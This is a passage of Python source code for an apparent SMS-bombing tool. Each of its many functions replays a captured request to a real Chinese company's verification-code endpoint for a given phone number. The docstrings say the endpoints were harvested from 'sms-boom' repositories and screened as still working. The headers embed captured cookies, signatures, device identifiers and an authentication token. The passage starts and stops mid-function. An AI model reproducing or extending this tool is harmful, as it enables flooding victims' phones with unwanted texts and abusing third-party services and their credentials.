    logger.info(f'jihuanshe失败：{j.get("msg") or j.get("message")}')
    return None


def hulian120(tab, browser, phone, dry_run=True):
    """188 互联120（hsjapi.hulian120.com）——来自 GitHub taji428/taji 的拓极测压页面
    （322 个 async send_sms_N 函数，用 stub fetch 捕获后随机号重放筛出）。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      POST https://hsjapi.hulian120.com/userService/api/app/user/nurse/login/loginPhoneSendCode
           JSON {"loginType": "1", "phone": "<手机号>"}
        -> {"code":100000,"msg":"操作成功","data":2,"dataExt":null,"success":true}   # 成功
        非法号 12345 -> {"code":100001,"msg":"手机号格式有误","data":null,"dataExt":null,"success":false}

    成功判定：code == 100000 且 success 为 true。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'hulian120失败：缺少 requests（{e}）')
        return None

    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36')
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'businessSource': '1',
        'User-Env': 'MiniProgram',
        'Accept': '*/*',
        'Content-Type': 'application/json',
        'Sec-Fetch-Site': 'same-site',
        'Sec-Fetch-Mode': 'cors',
        'terminalPlatform': '2',
        'Origin': 'https://ai.hulian120.com',
        'Referer': 'https://ai.hulian120.com/',
        'activity': '3248923489234',
        'loginType': 'WEB_AI',
        'Accept-Language': 'zh-CN,zh-Hans;q=0.9',
        'User-Agent': UA,
    })

    if dry_run:
        try:
            r = s.get('https://ai.hulian120.com/', timeout=10)
            logger.info(f'hulian120 dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'hulian120 dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://hsjapi.hulian120.com/userService/api/app/user/nurse/login/loginPhoneSendCode',
                   json={'loginType': '1', 'phone': phone}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'hulian120失败：请求异常 {e}')
        return None

    logger.info(f'----hulian120{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 100000 and j.get('success') is True:
        return body
    logger.info(f'hulian120失败：{j.get("msg") or j.get("code")}')
    return None


def yinghecloud(tab, browser, phone, dry_run=True):
    """189 yinghecloud（live-server.yinghecloud.com）——来自 GitHub taji428/taji 的拓极测压页面
    （322 个 async send_sms_N 函数，stub fetch 捕获后随机号重放 + 12345 双测筛出，上轮有效未用）。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      POST https://live-server.yinghecloud.com/api/v1/common/sendPhoneCode
           JSON {"phone":"<手机号>","role":10,"type":7,"reset":true}
        -> {"code":1200,"msg":"验证码发送成功","data":"验证码发送成功"}   # 成功
        非法号 12345 -> {"code":1500,"msg":"手机号异常","err":"手机号格式异常"}

    成功判定：code == 1200 或 msg 含「验证码发送成功」。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'yinghecloud失败：缺少 requests（{e}）')
        return None

    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36')
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'traceid': 'qs41d9522062046b3cfd49e190ee61',
        'charset': 'utf-8',
        'role': '10',
        'latitude': '',
        'platformid': 'yjt',
        'version': '1.2.01',
        'platform': 'wx-mini',
        'network': 'wifi',
        'share_id': '1',
        'authorization': 'Bearer',
        'system': 'Android 15',
        'model': 'V2403A',
        'content-type': 'application/json',
        'osversion': '15',
        'loginappid': '10020',
        'brand': 'vivo',
        'osname': 'android',
        'longitude': '',
        'Referer': 'https://servicewechat.com/wx87852a2ac8a9a856/40/page-frame.html',
        'User-Agent': UA,
    })

    if dry_run:
        try:
            r = s.get('https://live-server.yinghecloud.com/', timeout=10)
            logger.info(f'yinghecloud dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'yinghecloud dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://live-server.yinghecloud.com/api/v1/common/sendPhoneCode',
                   json={'phone': phone, 'role': 10, 'type': 7, 'reset': True}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'yinghecloud失败：请求异常 {e}')
        return None

    logger.info(f'----yinghecloud{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 1200 or '验证码发送成功' in str(j.get('msg')):
        return body
    logger.info(f'yinghecloud失败：{j.get("msg") or j.get("code")}')
    return None


def hosian(tab, browser, phone, dry_run=True):
    """190 hosian（game.hosian.com）——来自 GitHub taji428/taji 的拓极测压页面
    （322 个 async send_sms_N 函数，stub fetch 捕获后随机号重放 + 12345 双测筛出）。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      POST https://game.hosian.com/api/sms
           JSON {"phone": "<手机号>"}
        -> {"code":200,"msg":"操作成功","data":{}}     # 成功
        非法号 12345 -> {"code":402,"msg":"手机号码异常","data":{}}

    成功判定：code == 200。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'hosian失败：缺少 requests（{e}）')
        return None

    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36')
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'Accept': '*/*',
        'Authorization': '',
        'clientId': '',
        'locale': 'zh',
        'Accept-Language': 'zh-CN,zh-Hans;q=0.9',
        'Content-Type': 'application/json',
        'tenantId': '0',
        'lang': 'zh_CN',
        'sign': '267670e6d840493d6a252e44bc86805bb3a8aab0740c436a5e600c557f197fdb',
        'User-Agent': UA,
    })

    if dry_run:
        try:
            r = s.get('https://game.hosian.com/', timeout=10)
            logger.info(f'hosian dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'hosian dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://game.hosian.com/api/sms', json={'phone': phone}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'hosian失败：请求异常 {e}')
        return None

    logger.info(f'----hosian{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 200:
        return body
    logger.info(f'hosian失败：{j.get("msg") or j.get("code")}')
    return None


def iskytrip(tab, browser, phone, dry_run=True):
    """191 iskytrip（gateway.iskytrip.com，在机场plus）——来自 GitHub taji428/taji 的拓极测压页面
    （322 个 async send_sms_N 函数，stub fetch 捕获后随机号重放 + 12345 双测筛出）。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      POST https://gateway.iskytrip.com/api/user/usermanger/getPhoneVerify
           JSON {"header": {..., "timestamp": <秒级时间戳>, ...}, "request": "<手机号>"}
        -> {"resultCode":"0","resultData":true,"success":true,...}        # 成功
        非法号 12345 -> {"resultCode":"-1","errMsg":"手机号码不能为空或者非法[00]","success":false}

    成功判定：resultData is True / success is True。
    """
    try:
        import time as _time

        import requests
    except Exception as e:
        logger.info(f'iskytrip失败：缺少 requests（{e}）')
        return None

    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36')
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'content-type': 'application/json',
        'User-Agent': UA,
        'Referer': 'https://servicewechat.com/wx5e3a6a1c50ee7515/437/page-frame.html',
    })

    if dry_run:
        try:
            r = s.get('https://gateway.iskytrip.com/', timeout=10)
            logger.info(f'iskytrip dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'iskytrip dry-run：连通性检查异常 {e}')
        return None

    body_json = {
        'header': {
            'appId': '60101', 'channelSource': '100', 'clientName': '在机场plus微信小程序',
            'clientVersion': '2.7.2.8', 'customerData': '', 'deviceType': '3',
            'timestamp': int(_time.time()), 'token': '', 'uid': '',
            'deviceId': '980fc4c7-500c-4f65-8b42-fcf616148834', 'version': 'v1.0.0', 'scene': '',
        },
        'request': phone,
    }
    try:
        r = s.post('https://gateway.iskytrip.com/api/user/usermanger/getPhoneVerify',
                   json=body_json, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'iskytrip失败：请求异常 {e}')
        return None

    logger.info(f'----iskytrip{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('resultData') is True or j.get('success') is True:
        return body
    logger.info(f'iskytrip失败：{j.get("errMsg") or j.get("resultCode")}')
    return None


def starrypro(tab, browser, phone, dry_run=True):
    """193 starrypro（starrypro.lastsurvivor.cn）——来自 GitHub taji428/taji 的拓极测压页面
    （322 个 async send_sms_N 函数，stub fetch 捕获后随机号重放 + 12345 双测筛出，上轮有效未用）。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      POST https://starrypro.lastsurvivor.cn/starry/fetchVerifyCode
           form data=<urlencoded JSON {"mobile":"<手机号>"}>
        -> {"code":200,"message":"验证码已发送","content":null}    # 成功
        非法号 12345 -> {"code":500,"message":"请输入11位手机号码"}

    成功判定：code == 200。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'starrypro失败：缺少 requests（{e}）')
        return None

    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36')
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'version': 'ios|2.11.14|477',
        'Accept': '*/*',
        'channel': 'iOS',
        'userid': '',
        'Accept-Language': 'zh-CN,zh-Hans;q=0.9',
        'token': '',
        'Content-Type': 'application/x-www-form-urlencoded',
        'deviceid': '8A3DBB5F-4752-44B5-92A5-F8477922031A',
        'osmodel': 'iPhone 11',
        'oaid': '',
        'distinctid': '34C2DC4D-01DF-46D9-9EF4-95FE199CC826_2',
        'osversion': '18.7',
        'User-Agent': UA,
    })

    if dry_run:
        try:
            r = s.get('https://starrypro.lastsurvivor.cn/', timeout=10)
            logger.info(f'starrypro dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'starrypro dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://starrypro.lastsurvivor.cn/starry/fetchVerifyCode',
                   data={'data': '{"mobile":"' + phone + '"}'}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'starrypro失败：请求异常 {e}')
        return None

    logger.info(f'----starrypro{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 200:
        return body
    logger.info(f'starrypro失败：{j.get("message") or j.get("code")}')
    return None


def gdccdz(tab, browser, phone, dry_run=True):
    """194 gdccdz（gdccdz.jmbg.com.cn:1443）——来自 GitHub taji428/taji 的拓极测压页面
    （322 个 async send_sms_N 函数，stub fetch 捕获后随机号重放 + 12345 双测筛出，上轮有效未用）。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      POST https://gdccdz.jmbg.com.cn:1443/charging/end_user/get_phone_message
           form phoneNumber=<手机号>&smsType=LOGIN_CONFIRN
        -> {"success":"1","errorCode":"","errorMsg":"","data":1}    # 成功
        非法号 12345 -> {"success":"1","errorCode":"","errorMsg":"","data":0}

    成功判定：data == 1。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'gdccdz失败：缺少 requests（{e}）')
        return None

    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36')
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'xweb_xhr': '1',
        'loginType': 'WECHAT',
        'user-agent': UA,
        'content-type': 'application/x-www-form-urlencoded',
        'accept': '*/*',
        'sec-fetch-site': 'cross-site',
        'sec-fetch-mode': 'cors',
        'sec-fetch-dest': 'empty',
        'referer': 'https://servicewechat.com/wx84a8d1a2e6b14e8f/2/page-frame.html',
        'accept-language': 'zh-CN,zh;q=0.9',
    })

    if dry_run:
        try:
            r = s.get('https://gdccdz.jmbg.com.cn:1443/', timeout=10)
            logger.info(f'gdccdz dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'gdccdz dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://gdccdz.jmbg.com.cn:1443/charging/end_user/get_phone_message',
                   data={'phoneNumber': phone, 'smsType': 'LOGIN_CONFIRN'}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'gdccdz失败：请求异常 {e}')
        return None

    logger.info(f'----gdccdz{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if str(j.get('data')) == '1':
        return body
    logger.info(f'gdccdz失败：data={j.get("data")} {j.get("errorMsg")}')
    return None


def ycfwcx(tab, browser, phone, dry_run=True):
    """195 ycfwcx（www.ycfwcx.com:12399）——来自 GitHub taji428/taji 的拓极测压页面
    （322 个 async send_sms_N 函数，stub fetch 捕获后随机号重放 + 12345 双测筛出，上轮有效未用）。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      GET https://www.ycfwcx.com:12399/GetVcodeAction.do?act=reg&mobilePhone=<手机号>
        -> {"result":"0","msg":"成功"}                    # 成功
        非法号 12345 -> {"result":"1","msg":"获取错误，请重新获取"}

    成功判定：result == "0"。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'ycfwcx失败：缺少 requests（{e}）')
        return None

    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36')
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'charset': 'utf-8',
        'User-Agent': UA,
        'content-type': 'text/xml;charset=UTF-8',
        'Referer': 'https://servicewechat.com/wx614f5d6294b6da99/41/page-frame.html',
    })

    if dry_run:
        try:
            r = s.get('https://www.ycfwcx.com:12399/', timeout=10)
            logger.info(f'ycfwcx dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'ycfwcx dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.get('https://www.ycfwcx.com:12399/GetVcodeAction.do',
                  params={'act': 'reg', 'mobilePhone': phone}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'ycfwcx失败：请求异常 {e}')
        return None

    logger.info(f'----ycfwcx{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if str(j.get('result')) == '0':
        return body
    logger.info(f'ycfwcx失败：{j.get("msg") or j.get("result")}')
    return None


def maogp(tab, browser, phone, dry_run=True):
    """198 猫格（app.maogp.com）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （site17 已弃用的余量，双测通过未用）。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      POST https://app.maogp.com/api/user/login/sendMobileCode
           JSON {"mobile":"<手机号>","email":"","verifyToken":"","event":"login"}
        -> {"code":0,"message":"success","data":null}                # 成功
        非法号 12345 -> {"code":1001,"message":"手机号格式不正确","data":null}

    成功判定：code == 0 且 message == success。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'maogp失败：缺少 requests（{e}）')
        return None

    UA = ('Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) '
          'AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 '
          'Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)')
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'X-Client-Type': 'app',
        'utc': '8',
        'buildTime': '2609041602',
        'timezone': '',
        'locale': 'zh-Hans',
        'version': '1.0.8',
        'platform': 'android 14',
        'Authorization': 'Bearer null',
        'Secret': '0gFQZetATyiPfspSCJ6f7A==',
        'uid': '',
        'datetime': 'Wed Sep 23 2026 15:20:38 GMT+0800 (CST)',
        'X-Locale-Code': '',
        'device': 'vivo iPA2375',
        'timestamp': '1.790148038736E9',
        'user-agent': UA,
        'Content-Type': 'application/json',
        'Cookie': 'server_session_41c7c720=7a2bca87b80e71bebc2c35daee0eb922',
    })

    if dry_run:
        try:
            r = s.get('https://app.maogp.com/', timeout=10)
            logger.info(f'maogp dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'maogp dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://app.maogp.com/api/user/login/sendMobileCode',
                   json={'mobile': phone, 'email': '', 'verifyToken': '', 'event': 'login'},
                   timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'maogp失败：请求异常 {e}')
        return None

    logger.info(f'----maogp{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 0 and str(j.get('message')) == 'success':
        return body
    logger.info(f'maogp失败：{j.get("message") or j.get("code")}')
    return None


def gaodun(tab, browser, phone, dry_run=True):
    """200 高顿教育（apigateway.gaodun.com）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_229，此前双测通过但未用的余量；site17 未占用）。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      POST https://apigateway.gaodun.com/passport/api/v1/captcha/send
           JSON {"clientType":"Android","languageType":"CH","phone":"<手机号>",
                 "sessionId":"Q2X3GJP7H50woiyiszeg7xa36360efdt9i7bjc6vzmgms",
                 "source":"130111","tpl":"","version":"v2"}
        -> {"status":0,"info":"成功","data":{"msg":"SUCCESS"}}    # 成功
        非法号 12345 -> {"status":1610614635,"info":"用户验证票据不能为空","data":null}

    成功判定：status == 0。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'gaodun失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'User-Agent': 'GdClient/10.1.17 Android/14 FuntouchOS/4 GdNetwork/1.0.7',
        'Authentication': 'Basic eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpc3MiOiIxMjAwMDMiLCJkYXRhIjoia21SaFplcmxHaXUvSWtOakpqU0JkWTBsTHNNRUxJa0Y1SzhFMmttTmErdENTNGloWVBrTEZlaGpiL01DbE5KOWpxYThtYlAycm9nWTgzUXd6VVFHQVA2L3VIbzF6MUs3cXRyVGdqVHBwUjZHck16SFRsY3ByVDFMQkFmUzlHTlFDSDk1NCtQMzJ1RWNJelJka1JUZmZnPT0iLCJleHAiOjE3OTA4MjU3NTR9.LsMkdZ2UTqmj4FLWC7lBbImcFvfYnXV2jmopAutkfRo',
        'ApiVersion': '300',
        'X-Requested-Extend': '{"apiConfigVersion":"300","appStore":"vivo","appVersion":"300","phoneBrand":"vivo","appScheme":"gaodunapp","deviceId":"2759a8e24eb8b31a4b8194c885e3392a6","appChannel":"vivo","appChannelName":"android"}',
        'Content-Type': 'application/json; charset=UTF-8',
    })

    if dry_run:
        try:
            r = s.get('https://www.gaodun.com/', timeout=10)
            logger.info(f'gaodun dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'gaodun dry-run：连通性检查异常 {e}')
        return None

    payload = {'clientType': 'Android', 'languageType': 'CH', 'phone': phone,
               'sessionId': 'Q2X3GJP7H50woiyiszeg7xa36360efdt9i7bjc6vzmgms',
               'source': '130111', 'tpl': '', 'version': 'v2'}
    try:
        r = s.post('https://apigateway.gaodun.com/passport/api/v1/captcha/send',
                   json=payload, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'gaodun失败：请求异常 {e}')
        return None

    logger.info(f'----gaodun{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('status') == 0:
        return body
    logger.info(f'gaodun失败：{j.get("info") or j.get("status")}')
    return None


def jinnuodai(tab, browser, phone, dry_run=True):
    """201 金诺贷（hyqb.jinnuodai.com.cn）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_005，此前双测通过但未用的余量；site17 未占用）。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      POST https://hyqb.jinnuodai.com.cn/api/v2/sms/send?phone=<手机号>
           headers: Authorization "", distributorId 289, tag sbqb-speed
        -> {"code":200,"message":null,"data":60,...,"success":true}   # 成功
        非法号 12345 -> {"code":500,"message":"手机号格式不正确"}

    成功判定：code == 200。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'jinnuodai失败：缺少 requests（{e}）')
        return None

    UA = ('Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 '
          '(KHTML, like Gecko) Mobile/15E148')
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'Accept': 'application/json, text/plain, */*',
        'Authorization': '',
        'distributorId': '289',
        'tag': 'sbqb-speed',
        'Content-Type': 'application/json;charset=utf-8;',
        'User-Agent': UA,
    })

    if dry_run:
        try:
            r = s.get('https://hyqb.jinnuodai.com.cn/', timeout=10)
            logger.info(f'jinnuodai dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'jinnuodai dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://hyqb.jinnuodai.com.cn/api/v2/sms/send',
                   params={'phone': phone}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'jinnuodai失败：请求异常 {e}')
        return None

    logger.info(f'----jinnuodai{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 200:
        return body
    logger.info(f'jinnuodai失败：{j.get("message") or j.get("code")}')
    return None


def touker(tab, browser, phone, dry_run=True):
    """202 天汇/同花顺（m.touker.com）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_006，此前双测通过但未用的余量；site17 未占用）。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      POST https://m.touker.com/account/stock/guide/index/sendSmsCode.do
           form phone=<手机号>&deviceUUID=v1__PImPF1SOA0x3wvaJrHJZEA
        -> {"memo":"短信发送成功","respCode":"000000"}      # 成功
        非法号 12345 -> {"memo":"手机号不合法","respCode":"001026"}

    成功判定：respCode == "000000"。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'touker失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'Accept': 'application/json, text/javascript, */*; q=0.01', 'Accept-Encoding': 'gzip, deflate, br, zstd', 'Pragma': 'no-cache', 'Cache-Control': 'no-cache', 'sec-ch-ua-platform': '"Android"', 'X-Requested-With': 'XMLHttpRequest', 'sec-ch-ua': '"Chromium";v="130", "Android WebView";v="130", "Not?A_Brand";v="99"', 'sec-ch-ua-mobile': '?0', 'Origin': 'https://m.touker.com', 'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://m.touker.com/account/stock/guide/index.htm?referrer=https://m.touker.com/hbzqkhview/index.html', 'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7', 'Cookie': 'acw_tc=0a5cc91617613252880581805efe76563a0f06a09fff5298a7eb35877d4ac3; _b_=e768bf6f-a4fc-4de5-941d-e500a59d48128E01CE61; deviceInfo=%7B%22macAddress%22%3A%22%22%2C%22systemName%22%3A%22Android%22%2C%22model%22%3A%22%22%2C%22appVerion%22%3A%2215%22%2C%22localizedModel%22%3A%22%22%2C%22uuid%22%3A%22%22%2C%22systemVersion%22%3A%2215%22%2C%22phoneNum%22%3A%22%22%2C%22ipAdress%22%3A%22%22%2C%22idfa%22%3A%22%22%2C%22imsi%22%3A%22%22%2C%22iccid%22%3A%22%22%2C%22rmpn%22%3A%22%22%2C%22dev%22%3A%22HB-H5%22%7D; sajssdk_2015_cross_new_user=1; sensorsdata2015jssdkcross=%7B%22distinct_id%22%3A%2219a172b0d29829-048cad55e52bc14-1713104a-923544-19a172b0d2b67b%22%2C%22first_id%22%3A%22%22%2C%22props%22%3A%7B%22%24latest_traffic_source_type%22%3A%22%E7%9B%B4%E6%8E%A5%E6%B5%81%E9%87%8F%22%2C%22%24latest_search_keyword%22%3A%22%E6%9C%AA%E5%8F%96%E5%88%B0%E5%80%BC_%E7%9B%B4%E6%8E%A5%E6%89%93%E5%BC%80%22%2C%22%24latest_referrer%22%3A%22%22%7D%2C%22identities%22%3A%22eyIkaWRlbnRpdHlfY29va2llX2lkIjoiMTlhMTcyYjBkMjk4MjktMDQ4Y2FkNTVlNTJiYzE0LTE3MTMxMDRhLTkyMzU0NC0xOWExNzJiMGQyYjY3YiJ9%22%2C%22history_login_id%22%3A%7B%22name%22%3A%22%22%2C%22value%22%3A%22%22%7D%2C%22%24device_id%22%3A%2219a172b0d29829-048cad55e52bc14-1713104a-923544-19a172b0d2b67b%22%7D; partnerCode=', 'User-Agent': 'Mozilla/5.0 (Linux; Android 15; OPD2404 Build/UKQ1.231108.001) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.6723.58 Mobile Safari/537.36'})

    if dry_run:
        try:
            r = s.get('https://m.touker.com/', timeout=10)
            logger.info(f'touker dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'touker dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://m.touker.com/account/stock/guide/index/sendSmsCode.do',
                   data={'phone': phone, 'deviceUUID': 'v1__PImPF1SOA0x3wvaJrHJZEA'}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'touker失败：请求异常 {e}')
        return None

    logger.info(f'----touker{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if str(j.get('respCode')) == '000000':
        return body
    logger.info(f'touker失败：{j.get("memo") or j.get("respCode")}')
    return None


def guominpension(tab, browser, phone, dry_run=True):
    """203 国民养老（unifyapp.guominpension.com）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_007，此前双测通过但未用的余量；site17 未占用）。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      POST https://unifyapp.guominpension.com/publicapi/unifyapp-admin/app/sendCheckSmsCode
           JSON {"msgType":"01","mobile":"<手机号>"}
        -> {"status":200,"message":"请求成功","data":true}         # 成功
        非法号 12345 -> {"status":-1,"message":"请输入正确的手机号码","data":null}

    成功判定：status == 200 且 data 为 true。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'guominpension失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'Accept': 'application/json', 'Content-Type': 'application/json;charset=utf-8', 'lockandlock': 'xxx', '_ZaServerEncrypt': '1', '_IsZaWebEncrypt': '1', '_ZaGateWayEncrypt': '0', 't': 'android', 'dslDeviceID': '9f4ed233-6a29-43d7-8a8a-0e71f22df7c7', 'v': '1.6.1', 'appPushToken': '022205e64067ef434c45646c33683f39b443', 'osVersion': '15', 'osDevice': 'OPD2404', 'deviceId': '19b9dea7fb19a3a8', 'zaid': '19b9dea7fb19a3a8', 'bizOrigin': 'oppo', 'traceId': 'be3739c7-3329-446e-abc1-063317579a14', 'appCode': 'com.guomin.insurance', 'idfa': '19b9dea7fb19a3a8', 'sign': 'cc37988c6af6bebbcc5c40a54839e404', 'User-Agent': 'Mozilla/5.0 (Linux; Android 15; OPD2404 Build/UKQ1.231108.001) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.6723.58 Mobile Safari/537.36'})

    if dry_run:
        try:
            r = s.get('https://www.guominpension.com/', timeout=10)
            logger.info(f'guominpension dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'guominpension dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://unifyapp.guominpension.com/publicapi/unifyapp-admin/app/sendCheckSmsCode',
                   json={'msgType': '01', 'mobile': phone}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'guominpension失败：请求异常 {e}')
        return None

    logger.info(f'----guominpension{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('status') == 200 and j.get('data') is True:
        return body
    logger.info(f'guominpension失败：{j.get("message") or j.get("status")}')
    return None


def daoran(tab, browser, phone, dry_run=True):
    """204 道然（fly.daoran.tv）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_030，此前双测通过但未用的余量；site17 未占用）。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      POST https://fly.daoran.tv/API_UBP/send/login/code
           JSON {"phoneNumber":"<手机号>","project":"lyhxcx",...,"sign":"...","item":"o3"}
        -> {"code":10000000,"text":"验证码已发送至您的手机，请注意查收～"}   # 成功
        非法号 12345 -> {"code":10000005,"text":"手机号码非法"}

    成功判定：code == 10000000。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'daoran失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': 'okhttp/3.12.10', 'md5': 'SkvyrWqK9QHTdCT12Rhxunjx+WwMTe9y4KwgeASFDhbYabRSPskR0Q==', 'sign': 'MmhTLnUjLLHi48rk9zwBANI3OX3f5EffDpHK7XK6pDYsKlViUBkEq2L3rvuB9paLIxg/fdNDY3DZ/pO3447Ipg==', 'project': 'lyhxcx', 'item': 'o3', 'Content-Type': 'application/json; charset=UTF-8', 'Cookie': 'JSESSIONID=D0EAFF1A08B9B982AFBF962462F46C7C'})

    if dry_run:
        try:
            r = s.get('https://fly.daoran.tv/', timeout=10)
            logger.info(f'daoran dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
